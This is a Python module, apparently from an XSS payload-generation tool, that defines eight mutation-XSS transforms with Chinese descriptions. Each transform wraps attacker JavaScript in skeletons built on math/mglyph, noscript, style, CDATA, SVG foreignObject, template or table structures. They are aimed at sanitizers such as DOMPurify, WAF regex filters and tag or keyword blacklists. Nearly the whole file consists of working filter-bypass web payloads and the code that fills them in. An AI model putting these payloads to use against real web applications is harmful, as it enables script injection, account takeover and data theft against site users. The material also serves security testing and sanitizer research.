"""Mutation-XSS structural transforms (knowledge-only parser differentials)."""

from __future__ import annotations

import html

from ._helpers import js_inner
from .base import Transform


class _MxssTransform(Transform):
    skeleton: str = ""
    category = "mxss"
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "dom_sink",
        "iframe_srcdoc",
        "svg",
    )
    browser_scope = ("chrome", "firefox", "safari", "edge")

    def apply(self, payload: str) -> str:
        code = html.escape(js_inner(payload), quote=True)
        return self.skeleton.replace("{code}", code)


class MxssMathMglyphTransform(_MxssTransform):
    id = "mxss_math_mglyph"
    name = "mXSS：math/mglyph 解析链"
    category = "mxss"
    description = "利用 MathML 整合点与 mglyph/style 重新解析的结构差异。"
    applicable_when = ("dom_sink_whitelist", "filter_waf_regex", "filter_script_keyword")
    skeleton = '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror={code}&gt;">'
    risk_note = "需进入 innerHTML/DOMPurify 等解析-序列化链；可达性依赖解析器与清洗器版本。"
    example = "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror={JSCode}&gt;\">"


class MxssNoscriptBreakoutTransform(_MxssTransform):
    id = "mxss_noscript_breakout"
    name = "mXSS：noscript 闭合差异"
    category = "mxss"
    description = "利用 noscript 在脚本开启/关闭时的不同解析路径制造标签逃逸。"
    applicable_when = ("dom_sink_whitelist", "filter_script_keyword", "filter_waf_regex")
    skeleton = '<noscript><p title="</noscript><img src=x onerror="{code}">">'
    risk_note = "需要脚本启用/禁用路径差异与二次解析；现代解析器可能已修复特定形态。"
    example = '<noscript><p title="</noscript><img src=x onerror="{JSCode}">">'


class MxssStyleBreakoutTransform(_MxssTransform):
    id = "mxss_style_breakout"
    name = "mXSS：style 闭合差异"
    category = "mxss"
    description = "利用 style 原始文本与 title 属性边界制造重新解析。"
    applicable_when = ("dom_sink_whitelist", "filter_waf_regex", "tag_blacklist")
    skeleton = '<style><a title="</style><img src=x onerror="{code}">">'
    risk_note = "需要清洗器先序列化再重新解析；浏览器直接加载时通常不会按该结构执行。"
    example = '<style><a title="</style><img src=x onerror="{JSCode}">">'


class MxssCommentBreakoutTransform(_MxssTransform):
    id = "mxss_comment_breakout"
    name = "mXSS：注释内标签"
    category = "mxss"
    description = "把事件载体放入 HTML 注释，观察去注释/序列化顺序差异。"
    applicable_when = ("dom_sink_whitelist", "filter_waf_regex")
    skeleton = '<!--<img src=x onerror="{code}">-->'
    risk_note = "注释内标签通常不执行；只有清洗器/序列化器错误移除注释边界时才可能进入解析。"
    example = '<!--<img src=x onerror="{JSCode}">-->'


class MxssCdataBreakoutTransform(_MxssTransform):
    id = "mxss_cdata_breakout"
    name = "mXSS：CDATA 差异"
    category = "mxss"
    description = "用 CDATA 区段包裹标签，观察 HTML 与 XML/SVG 解析器对 CDATA 的不同处理。"
    applicable_when = ("dom_sink_whitelist", "filter_waf_regex")
    skeleton = '<![CDATA[<img src=x onerror="{code}">]]>'
    risk_note = "HTML 命名空间中 CDATA 是 bogus comment；SVG/XML 中才是 CDATA，需命名空间切换。"
    example = '<![CDATA[<img src=x onerror="{JSCode}">]]>'


class MxssSvgForeignObjectTransform(_MxssTransform):
    id = "mxss_svg_foreignobject"
    name = "mXSS：SVG foreignObject"
    category = "mxss"
    description = "在 SVG foreignObject 内重新进入 HTML 解析模式。"
    applicable_when = ("dom_sink_whitelist", "filter_script_keyword", "tag_blacklist")
    skeleton = '<svg><foreignObject><img src=x onerror="{code}"></foreignObject></svg>'
    risk_note = "foreignObject 内部按 HTML 解析；清洗器与解析器版本决定属性事件是否能保留。"
    example = '<svg><foreignObject><img src=x onerror="{JSCode}"></foreignObject></svg>'


class MxssTemplateWrapTransform(_MxssTransform):
    id = "mxss_template_wrap"
    name = "mXSS：template 惰性内容"
    category = "mxss"
    description = "把 SVG script 结构包进 template 的惰性内容，观察序列化后重新解析。"
    applicable_when = ("dom_sink_whitelist", "filter_script_keyword", "filter_waf_regex")
    skeleton = "<template><svg><script>{code}</script></svg></template>"
    risk_note = "template 内容不会立即执行；需要后续把内容移入文档/重新解析。"
    example = "<template><svg><script>{JSCode}</script></svg></template>"


class MxssTableWrapTransform(_MxssTransform):
    id = "mxss_table_wrap"
    name = "mXSS：table 内 script 解析差异"
    category = "mxss"
    description = "在 table 的 foster-parenting 路径中插入 SVG script，观察表内解析差异。"
    applicable_when = ("dom_sink_whitelist", "tag_blacklist", "filter_waf_regex")
    skeleton = "<table><svg><script>{code}</script></svg></table>"
    risk_note = "table 的 foster parenting 会移动节点；能否执行取决于解析器/清洗器版本与命名空间。"
    example = "<table><svg><script>{JSCode}</script></svg></table>"


BUILTIN_MXSS_TRANSFORMS: tuple[type[Transform], ...] = (
    MxssMathMglyphTransform,
    MxssNoscriptBreakoutTransform,
    MxssStyleBreakoutTransform,
    MxssCommentBreakoutTransform,
    MxssCdataBreakoutTransform,
    MxssSvgForeignObjectTransform,
    MxssTemplateWrapTransform,
    MxssTableWrapTransform,
)
